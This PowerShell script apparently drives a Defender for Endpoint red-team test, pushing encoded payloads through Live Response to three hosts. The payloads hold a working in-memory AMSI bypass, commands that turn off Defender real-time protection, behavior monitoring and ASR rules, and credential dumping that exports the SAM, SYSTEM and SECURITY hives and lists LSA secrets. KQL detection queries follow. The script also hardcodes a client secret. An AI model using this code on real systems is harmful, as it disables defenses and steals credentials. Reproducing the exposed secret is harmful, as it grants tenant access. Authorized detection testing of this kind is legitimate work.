$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token" }
Write-Output "AUTH: OK"

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'

$results = @{}
$startTime = Get-Date

function Submit-LR($machineId, $scriptName, $args_val, $comment) {
    $commentVal = if ($comment) { $comment } else { "iter10" }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
        return @{ Success = $true; Response = $resp; Error = $null }
    } catch {
        $errBody = $null
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" }
    }
}

function Wait-LR($actionId, $timeout_s) {
    $maxWait = if ($timeout_s) { $timeout_s } else { 180 }
    $elapsed = 0
    while ($elapsed -lt $maxWait) {
        Start-Sleep -Seconds 10
        $elapsed += 10
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $headers
            if ($status.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                return $status
            }
        } catch {}
    }
    return @{ status = 'TIMEOUT' }
}

function Get-LROutput($actionId) {
    try {
        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
        $rawResp = Invoke-RestMethod -Uri $dlResp.value -Method GET
        return $rawResp.script_output
    } catch {
        return "DOWNLOAD_FAILED: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $comment, $timeout_s) {
    Write-Output "`n--- $testName on $(if($machineId -eq $ws2){'ws2'}elseif($machineId -eq $ws4){'ws4'}else{'fs1'}) ---"
    $sub = Submit-LR $machineId $scriptName $args_val $comment
    if (-not $sub.Success) {
        Write-Output "  SUBMIT FAIL: $($sub.Error)"
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Output = $sub.Error; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        return
    }
    $actionId = $sub.Response.id
    Write-Output "  SUBMIT OK: id=$actionId"

    $final = Wait-LR $actionId $timeout_s
    if ($final.status -eq 'Succeeded') {
        $output = Get-LROutput $actionId
        $results[$testName] = @{ Status = 'SUCCESS'; Output = $output; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [SUCCESS] $testName"
    } else {
        $results[$testName] = @{ Status = 'FAILED'; Output = "Status=$($final.status)"; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [FAILED] $testName"
    }
}

function Run-AH($queryName, $kql) {
    Write-Output "  Running $queryName..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = $resp.Results
        $count = if ($rows) { $rows.Count } else { 0 }
        $sample = if ($count -gt 0) { ($rows | Select-Object -First 10 | ConvertTo-Json -Compress) } else { "" }
        $results[$queryName] = @{ Status = 'SUCCESS'; Output = "Rows=$count`n$sample"; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [SUCCESS] $queryName"
    } catch {
        $results[$queryName] = @{ Status = 'FAILED'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') }
        Write-Output "  [FAILED] $queryName"
    }
}

# ============================================================
# PHASE 0: SESSION CLEANUP
# ============================================================
Write-Output "=== PHASE 0: SESSION CLEANUP ==="
foreach ($mid in @($ws2, $ws4, $fs1)) {
    $name = if($mid -eq $ws2){'ws2'}elseif($mid -eq $ws4){'ws4'}else{'fs1'}
    Write-Output "  Checking $name..."
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$filter=machineId eq '$mid'&`$top=5&`$orderby=creationDateTimeUtc desc" -Headers $headers
        $active = @($acts.value | Where-Object { $_.status -in @('InProgress','Pending') })
        Write-Output "    Total: $($acts.value.Count), Active: $($active.Count)"
        foreach ($a in $active) {
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"iter10_cleanup"}' -ContentType 'application/json' | Out-Null
                Write-Output "    Cancelled $($a.id)"
            } catch { Write-Output "    Cancel failed: $($_.Exception.Message)" }
        }
    } catch { Write-Output "    Check failed: $($_.Exception.Message)" }
}
Start-Sleep -Seconds 15
Write-Output "  Waiting 15s..."

# ============================================================
# PHASE 1: TAMPER EXPLOIT EXPANSION — ws4 (RT=True!)
# Try to disable RT protection and add exclusions on ws4
# This is the REAL test — ws4 has full Defender active
# ============================================================
Write-Output "`n=== PHASE 1: TAMPER EXPLOIT ON WS4 (RT=True) ==="

$tamper_ws4_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== TAMPER_WS4 ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Current state
$pref = Get-MpPreference
$stat = Get-MpComputerStatus
Write-Output "TAMPER_PROT=$($pref.TamperProtection)"
Write-Output "RT_PREF=$($pref.DisableRealtimeMonitoring -eq $false)"
Write-Output "RT_STATUS=$($stat.RealTimeProtectionEnabled)"
Write-Output "BM_PREF=$($pref.DisableBehaviorMonitoring -eq $false)"
Write-Output "BM_STATUS=$($stat.BehaviorMonitorEnabled)"

# Test 1: Add exclusion path
try {
    Add-MpPreference -ExclusionPath "C:\Windows\Temp\test_excluded"
    $check = (Get-MpPreference).ExclusionPath
    if ($check -contains "C:\Windows\Temp\test_excluded") {
        Write-Output "ADD_EXCL_PATH=SUCCESS"
    } else {
        Write-Output "ADD_EXCL_PATH=ADDED_BUT_NOT_FOUND"
    }
} catch {
    Write-Output "ADD_EXCL_PATH=FAILED: $($_.Exception.Message)"
}

# Test 2: Add exclusion process
try {
    Add-MpPreference -ExclusionProcess "malware.exe"
    $check2 = (Get-MpPreference).ExclusionProcess
    if ($check2 -contains "malware.exe") {
        Write-Output "ADD_EXCL_PROC=SUCCESS"
    } else {
        Write-Output "ADD_EXCL_PROC=ADDED_BUT_NOT_FOUND"
    }
} catch {
    Write-Output "ADD_EXCL_PROC=FAILED: $($_.Exception.Message)"
}

# Test 3: Add exclusion extension
try {
    Add-MpPreference -ExclusionExtension ".evil"
    $check3 = (Get-MpPreference).ExclusionExtension
    if ($check3 -contains ".evil") {
        Write-Output "ADD_EXCL_EXT=SUCCESS"
    } else {
        Write-Output "ADD_EXCL_EXT=ADDED_BUT_NOT_FOUND"
    }
} catch {
    Write-Output "ADD_EXCL_EXT=FAILED: $($_.Exception.Message)"
}

# Test 4: Try to disable RT monitoring (BIG one!)
try {
    Set-MpPreference -DisableRealtimeMonitoring $true
    Start-Sleep 2
    $newStat = Get-MpComputerStatus
    Write-Output "DISABLE_RT=SET_OK RT_AFTER=$($newStat.RealTimeProtectionEnabled)"
    # Re-enable immediately
    Set-MpPreference -DisableRealtimeMonitoring $false
    Start-Sleep 2
    $restored = Get-MpComputerStatus
    Write-Output "RESTORE_RT=$($restored.RealTimeProtectionEnabled)"
} catch {
    Write-Output "DISABLE_RT=FAILED: $($_.Exception.Message)"
}

# Test 5: Try to disable behavior monitoring
try {
    Set-MpPreference -DisableBehaviorMonitoring $true
    Start-Sleep 2
    $newStat2 = Get-MpComputerStatus
    Write-Output "DISABLE_BM=SET_OK BM_AFTER=$($newStat2.BehaviorMonitorEnabled)"
    # Re-enable
    Set-MpPreference -DisableBehaviorMonitoring $false
} catch {
    Write-Output "DISABLE_BM=FAILED: $($_.Exception.Message)"
}

# Test 6: Try to set ASR rule to Disabled
try {
    $firstRule = "01443614-cd74-433a-b99e-2ecdc07bfc25"
    Set-MpPreference -AttackSurfaceReductionRules_Ids $firstRule -AttackSurfaceReductionRules_Actions 0
    Start-Sleep 1
    $asrAfter = (Get-MpPreference).AttackSurfaceReductionRules_Actions[0]
    Write-Output "DISABLE_ASR=SET_OK FIRST_RULE_AFTER=$asrAfter"
    # Restore to Audit (6)
    Set-MpPreference -AttackSurfaceReductionRules_Ids $firstRule -AttackSurfaceReductionRules_Actions 6
} catch {
    Write-Output "DISABLE_ASR=FAILED: $($_.Exception.Message)"
}

# Cleanup exclusions
try { Remove-MpPreference -ExclusionPath "C:\Windows\Temp\test_excluded" } catch {}
try { Remove-MpPreference -ExclusionProcess "malware.exe" } catch {}
try { Remove-MpPreference -ExclusionExtension ".evil" } catch {}

# Verify cleanup
$final = Get-MpPreference
Write-Output "FINAL_EXCL_PATHS=$($final.ExclusionPath -join ',')"
Write-Output "FINAL_EXCL_PROCS=$($final.ExclusionProcess -join ',')"
Write-Output "FINAL_EXCL_EXTS=$($final.ExclusionExtension -join ',')"
Write-Output "=== TAMPER_WS4_DONE ==="
'@

$tamper_ws4_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($tamper_ws4_payload))
Run-Test "TAMPER_WS4" $ws4 "st3_b64exec.ps1" $tamper_ws4_b64 "iter10_tamper_ws4"

Start-Sleep -Seconds 10

# ============================================================
# PHASE 2: COMPLETE AV BYPASS CHAIN — ws2
# Actually test: add exclusion, drop file, verify unscanned
# ============================================================
Write-Output "`n=== PHASE 2: AV BYPASS CHAIN (ws2) ==="

$avchain_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== AV_CHAIN ==="

# Step 1: AMSI bypass first
$a = [System.Runtime.InteropServices.Marshal]
$k32 = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string l); [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p); [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);' -Name 'K' -Namespace 'W' -PassThru
$amsiDll = $k32::LoadLibrary("amsi.dll")
$asbAddr = $k32::GetProcAddress($amsiDll, "AmsiScanBuffer")
$old = 0
$k32::VirtualProtect($asbAddr, [UIntPtr]5, 0x40, [ref]$old) | Out-Null
$patch = [byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)
$a::Copy($patch, 0, $asbAddr, 6)
Write-Output "AMSI_BYPASS=OK"

# Step 2: Add exclusion for temp path
$testPath = "C:\Windows\Temp\avtest_iter10"
try {
    Add-MpPreference -ExclusionPath $testPath
    Write-Output "EXCLUSION_ADDED=$testPath"
} catch {
    Write-Output "EXCLUSION_FAILED: $($_.Exception.Message)"
}

# Step 3: Create directory and drop EICAR test file
try {
    New-Item -Path $testPath -ItemType Directory -Force | Out-Null
    # EICAR test string (standard AV test pattern)
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    Set-Content -Path "$testPath\eicar_test.txt" -Value $eicar -Force
    if (Test-Path "$testPath\eicar_test.txt") {
        $sz = (Get-Item "$testPath\eicar_test.txt").Length
        Write-Output "EICAR_DROP=SUCCESS SIZE=$sz"
    } else {
        Write-Output "EICAR_DROP=DELETED_BY_DEFENDER"
    }
} catch {
    Write-Output "EICAR_DROP=FAILED: $($_.Exception.Message)"
}

# Step 4: Check if file survives (Defender might still scan despite exclusion)
Start-Sleep 3
if (Test-Path "$testPath\eicar_test.txt") {
    Write-Output "EICAR_SURVIVED=TRUE (exclusion working!)"
} else {
    Write-Output "EICAR_SURVIVED=FALSE (Defender still scanning)"
}

# Step 5: Drop test executable content (not real malware, just DLL header)
try {
    $testBytes = [byte[]](0x4D,0x5A,0x90,0x00,0x03,0x00,0x00,0x00) # MZ header
    [System.IO.File]::WriteAllBytes("$testPath\test_payload.dll", $testBytes)
    if (Test-Path "$testPath\test_payload.dll") {
        Write-Output "PAYLOAD_DROP=SUCCESS"
    } else {
        Write-Output "PAYLOAD_DROP=DELETED"
    }
} catch {
    Write-Output "PAYLOAD_DROP=FAILED: $($_.Exception.Message)"
}

# Step 6: Cleanup
try {
    Remove-Item -Path $testPath -Recurse -Force
    Remove-MpPreference -ExclusionPath $testPath
    Write-Output "CLEANUP=SUCCESS"
} catch {
    Write-Output "CLEANUP=PARTIAL: $($_.Exception.Message)"
}

# Step 7: Drop EICAR WITHOUT exclusion (control test)
try {
    $controlPath = "C:\Windows\Temp\control_test"
    New-Item -Path $controlPath -ItemType Directory -Force | Out-Null
    Set-Content -Path "$controlPath\eicar_control.txt" -Value $eicar -Force
    Start-Sleep 3
    if (Test-Path "$controlPath\eicar_control.txt") {
        Write-Output "CONTROL_EICAR=SURVIVED (Defender NOT scanning!)"
    } else {
        Write-Output "CONTROL_EICAR=DELETED (Defender IS scanning)"
    }
    Remove-Item -Path $controlPath -Recurse -Force -ErrorAction SilentlyContinue
} catch {
    Write-Output "CONTROL_TEST=FAILED: $($_.Exception.Message)"
}

Write-Output "=== AV_CHAIN_DONE ==="
'@

$avchain_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($avchain_payload))
Run-Test "AV_CHAIN" $ws2 "st3_b64exec.ps1" $avchain_b64 "iter10_avchain"

Start-Sleep -Seconds 10

# ============================================================
# PHASE 3: CRED_FS1 RETRY — Server2022 (no AMSI bypass needed)
# Smaller payload, focused on key credential data
# ============================================================
Write-Output "`n=== PHASE 3: CRED_FS1 RETRY ==="

$cred_fs1_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRED_FS1 ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Registry hive export
$tempDir = "C:\Windows\Temp"
foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
    $outFile = "$tempDir\$hive.hiv"
    Remove-Item $outFile -Force -ErrorAction SilentlyContinue
    $proc = Start-Process -FilePath "reg.exe" -ArgumentList "save HKLM\$hive $outFile /y" -Wait -PassThru -NoNewWindow
    if (Test-Path $outFile) {
        $sz = (Get-Item $outFile).Length
        $hdr = [System.IO.File]::ReadAllBytes($outFile) | Select-Object -First 4
        $hdrStr = [System.Text.Encoding]::ASCII.GetString($hdr)
        Write-Output "$hive`: OK SIZE=$sz HDR=$hdrStr"
        Remove-Item $outFile -Force
    } else {
        Write-Output "$hive`: FAILED exit=$($proc.ExitCode)"
    }
}

# Boot key
$bootParts = 0
foreach ($k in @('JD','Skew1','GBG','Data')) {
    try {
        $v = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k" -ErrorAction Stop
        $bootParts++
    } catch {}
}
Write-Output "BOOTKEY=$bootParts/4"

# LSA Secrets
$lsaPath = "HKLM:\SECURITY\Policy\Secrets"
$secrets = Get-ChildItem $lsaPath -ErrorAction SilentlyContinue
Write-Output "LSA_SECRET_COUNT=$($secrets.Count)"
foreach ($s in $secrets) {
    $name = $s.PSChildName
    try {
        $cv = Get-ItemProperty "$($s.PSPath)\CurrVal" -ErrorAction Stop
        $sz = if ($cv.'(default)') { $cv.'(default)'.Length } else { 0 }
        Write-Output "  $name CurrVal=$sz"
    } catch {
        Write-Output "  $name NO_CURRVAL"
    }
}

# Cached logons
$nlCache = Get-ItemProperty "HKLM:\SECURITY\Cache" -ErrorAction SilentlyContinue
$cachedCount = 0
if ($nlCache) {
    1..20 | ForEach-Object {
        $entry = $nlCache."NL`$$_"
        if ($entry -and ($entry | Where-Object { $_ -ne 0 }).Count -gt 0) { $cachedCount++ }
    }
}
Write-Output "CACHED_LOGONS=$cachedCount"

# Domain info (fs1 is domain member)
$cs = Get-CimInstance Win32_ComputerSystem
Write-Output "DOMAIN=$($cs.Domain) ROLE=$($cs.DomainRole)"

# Kerberos tickets
$kerbPath = "HKLM:\SECURITY\Cache"
try {
    $kerbKeys = Get-Item "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\Kerberos\Domains" -ErrorAction Stop
    $domains = $kerbKeys.GetSubKeyNames()
    Write-Output "KERB_DOMAINS=$($domains -join ',')"
} catch {
    Write-Output "KERB_DOMAINS=N/A"
}

# LSASS check
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
Write-Output "LSASS_PID=$($lsass.Id)"
$runAsPPL = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name RunAsPPL -ErrorAction SilentlyContinue
Write-Output "RUNAS_PPL=$($runAsPPL.RunAsPPL)"

Write-Output "=== CRED_FS1_DONE ==="
'@

$cred_fs1_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cred_fs1_payload))
Run-Test "CRED_FS1_RETRY" $fs1 "st3_b64exec.ps1" $cred_fs1_b64 "iter10_cred_fs1" 240

Start-Sleep -Seconds 10

# ============================================================
# PHASE 4: WS4 CRED WITH AMSI BYPASS (Win11, PPL=0x41)
# Test: AMSI bypass works, but LSASS should be denied
# ============================================================
Write-Output "`n=== PHASE 4: WS4 CRED WITH AMSI (Win11 PPL=0x41) ==="

$ws4_cred_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_CRED_AMSI ==="

# AMSI bypass first
$a = [System.Runtime.InteropServices.Marshal]
$k32 = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string l); [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p); [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);' -Name 'K' -Namespace 'W' -PassThru
$amsiDll = $k32::LoadLibrary("amsi.dll")
$asbAddr = $k32::GetProcAddress($amsiDll, "AmsiScanBuffer")
$old = 0
$k32::VirtualProtect($asbAddr, [UIntPtr]5, 0x40, [ref]$old) | Out-Null
$patch = [byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)
$a::Copy($patch, 0, $asbAddr, 6)
Write-Output "AMSI_BYPASS=OK"

# Now test LSASS access (should be denied on Win11 PPL=0x41)
$k32b = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")]
public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long i, int s, ref int r);
"@ -Name 'K2' -Namespace 'W2' -PassThru

$lsass = Get-Process lsass
Write-Output "LSASS_PID=$($lsass.Id)"

# Test various access levels
foreach ($access in @(
    @{name='QUERY_LIMITED'; val=0x1000},
    @{name='QUERY_INFO'; val=0x0400},
    @{name='VM_READ'; val=0x0010},
    @{name='VM_WRITE'; val=0x0020},
    @{name='DUP_HANDLE'; val=0x0040},
    @{name='ALL_ACCESS'; val=0x001F0FFF}
)) {
    $h = $k32b::OpenProcess($access.val, $false, $lsass.Id)
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    if ($h -ne [IntPtr]::Zero) {
        Write-Output "  $($access.name)=OK"
        $k32b::CloseHandle($h) | Out-Null
    } else {
        Write-Output "  $($access.name)=DENIED err=$err"
    }
}

# PPL check via NtQueryInformationProcess on self
$selfH = $k32b::OpenProcess(0x1000, $false, $PID)
$pplInfo = [long]0
$retLen = 0
$ntStatus = $k32b::NtQueryInformationProcess($selfH, 61, [ref]$pplInfo, 8, [ref]$retLen)
Write-Output "SELF_PPL=0x$($pplInfo.ToString('X2'))"
$k32b::CloseHandle($selfH) | Out-Null

# PPL on LSASS (should only work with QUERY_LIMITED)
$lsassH = $k32b::OpenProcess(0x1000, $false, $lsass.Id)
if ($lsassH -ne [IntPtr]::Zero) {
    $lsassPpl = [long]0
    $retLen2 = 0
    $ntStat2 = $k32b::NtQueryInformationProcess($lsassH, 61, [ref]$lsassPpl, 8, [ref]$retLen2)
    Write-Output "LSASS_PPL=0x$($lsassPpl.ToString('X2'))"
    $k32b::CloseHandle($lsassH) | Out-Null
} else {
    Write-Output "LSASS_PPL=CANNOT_QUERY"
}

# Registry hive export still works on Win11
$tempDir = "C:\Windows\Temp"
foreach ($hive in @('SAM','SECURITY')) {
    $outFile = "$tempDir\$hive.hiv"
    Remove-Item $outFile -Force -ErrorAction SilentlyContinue
    $proc = Start-Process -FilePath "reg.exe" -ArgumentList "save HKLM\$hive $outFile /y" -Wait -PassThru -NoNewWindow
    if (Test-Path $outFile) {
        $sz = (Get-Item $outFile).Length
        Write-Output "$hive`: OK SIZE=$sz"
        Remove-Item $outFile -Force
    } else {
        Write-Output "$hive`: FAILED exit=$($proc.ExitCode)"
    }
}

Write-Output "=== WS4_CRED_AMSI_DONE ==="
'@

$ws4_cred_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4_cred_payload))
Run-Test "WS4_CRED_AMSI" $ws4 "st3_b64exec.ps1" $ws4_cred_b64 "iter10_ws4cred"

Start-Sleep -Seconds 10

# ============================================================
# PHASE 5: ADVANCED HUNTING — ALERT QUERY FIX
# Fix the KQL syntax that keeps failing
# ============================================================
Write-Output "`n=== PHASE 5: ADVANCED HUNTING ==="

# Fix: Use DeviceAlertEvents which we know works
Run-AH "AH_ALERTS_ALL" "DeviceAlertEvents | where Timestamp > ago(24h) | summarize AlertCount=count() by DeviceName, Title, Severity | order by AlertCount desc | take 30"

# Fix: Remove invalid Timestamp reference
Run-AH "AH_ALERTS_DETAIL" "DeviceAlertEvents | where Timestamp > ago(24h) | project Timestamp, DeviceName, Title, Severity, Category | order by Timestamp desc | take 20"

# Our iter10 detections
Run-AH "AH_ITER10_DETECT" "DeviceEvents | where Timestamp > ago(1h) and DeviceName has_any('ws2','ws4','fs1') and ActionType has_any('Amsi','AntiMalware','Antivirus','Detection','Alert') | summarize n=count() by DeviceName, ActionType | order by n desc"

# Exclusion modification events (from our Tamper test)
Run-AH "AH_EXCL_EVENTS" "DeviceRegistryEvents | where Timestamp > ago(1h) and RegistryKey has 'Exclusions' | project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName, RegistryValueData | take 20"

# Process events from our iter10 activities
Run-AH "AH_ITER10_PROCS" "DeviceProcessEvents | where Timestamp > ago(30m) and InitiatingProcessFileName =~ 'senseir.exe' | summarize n=count() by DeviceName, FileName | order by n desc | take 20"

# ============================================================
# PHASE 6: TAMPER EXPLOIT ON WS2 — Disable RT then test
# ws2 has RT=False already, but test if we can toggle BM
# ============================================================
Write-Output "`n=== PHASE 6: DEFENDER CONFIG MANIPULATION (ws2) ==="

$defconfig_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEF_CONFIG ==="
Write-Output "HOST=$env:COMPUTERNAME"

# AMSI bypass first
$a = [System.Runtime.InteropServices.Marshal]
$k32 = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string l); [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p); [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);' -Name 'K' -Namespace 'W' -PassThru
$amsiDll = $k32::LoadLibrary("amsi.dll")
$asbAddr = $k32::GetProcAddress($amsiDll, "AmsiScanBuffer")
$old = 0
$k32::VirtualProtect($asbAddr, [UIntPtr]5, 0x40, [ref]$old) | Out-Null
$patch = [byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)
$a::Copy($patch, 0, $asbAddr, 6)
Write-Output "AMSI=BYPASSED"

$stat = Get-MpComputerStatus
Write-Output "BEFORE: RT=$($stat.RealTimeProtectionEnabled) BM=$($stat.BehaviorMonitorEnabled) OnAccess=$($stat.OnAccessProtectionEnabled)"

# Try enable RT (ws2 has RT=False)
try {
    Set-MpPreference -DisableRealtimeMonitoring $false
    Start-Sleep 3
    $after = Get-MpComputerStatus
    Write-Output "SET_RT_ON: RT=$($after.RealTimeProtectionEnabled)"
} catch {
    Write-Output "SET_RT_ON: FAILED $($_.Exception.Message)"
}

# Try toggle BM
try {
    Set-MpPreference -DisableBehaviorMonitoring $true
    Start-Sleep 2
    $bm1 = (Get-MpComputerStatus).BehaviorMonitorEnabled
    Write-Output "SET_BM_OFF: BM=$bm1"
    Set-MpPreference -DisableBehaviorMonitoring $false
    Start-Sleep 2
    $bm2 = (Get-MpComputerStatus).BehaviorMonitorEnabled
    Write-Output "SET_BM_ON: BM=$bm2"
} catch {
    Write-Output "TOGGLE_BM: FAILED $($_.Exception.Message)"
}

# Try toggle IOAV
try {
    Set-MpPreference -DisableIOAVProtection $true
    Start-Sleep 2
    $ioav1 = (Get-MpComputerStatus).IoavProtectionEnabled
    Write-Output "SET_IOAV_OFF: IOAV=$ioav1"
    Set-MpPreference -DisableIOAVProtection $false
} catch {
    Write-Output "TOGGLE_IOAV: FAILED $($_.Exception.Message)"
}

# Try disable script scanning
try {
    Set-MpPreference -DisableScriptScanning $true
    Start-Sleep 2
    Write-Output "SET_SCRIPTSCAN_OFF: SET_OK"
    Set-MpPreference -DisableScriptScanning $false
} catch {
    Write-Output "TOGGLE_SCRIPTSCAN: FAILED $($_.Exception.Message)"
}

# Final state
$final = Get-MpComputerStatus
Write-Output "AFTER: RT=$($final.RealTimeProtectionEnabled) BM=$($final.BehaviorMonitorEnabled) OnAccess=$($final.OnAccessProtectionEnabled)"

Write-Output "=== DEF_CONFIG_DONE ==="
'@

$defconfig_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($defconfig_payload))
Run-Test "DEF_CONFIG_WS2" $ws2 "st3_b64exec.ps1" $defconfig_b64 "iter10_defconfig"

# ============================================================
# SAVE RESULTS
# ============================================================
Write-Output "`n=== SAVING RESULTS ==="
$elapsed = ((Get-Date) - $startTime).TotalMinutes
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$failed = ($results.Values | Where-Object { $_.Status -ne 'SUCCESS' }).Count

Write-Output "Total time: $([math]::Round($elapsed,1)) minutes"
Write-Output "Total tests: $($results.Count)"
Write-Output "PASSED: $passed  FAILED: $failed"

$results | ConvertTo-Json -Depth 3 | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter10_iter10_results.txt" -Encoding Unicode
Write-Output "Results saved to iter10_iter10_results.txt"

Write-Output "`n=== ITER10 COMPLETE ==="
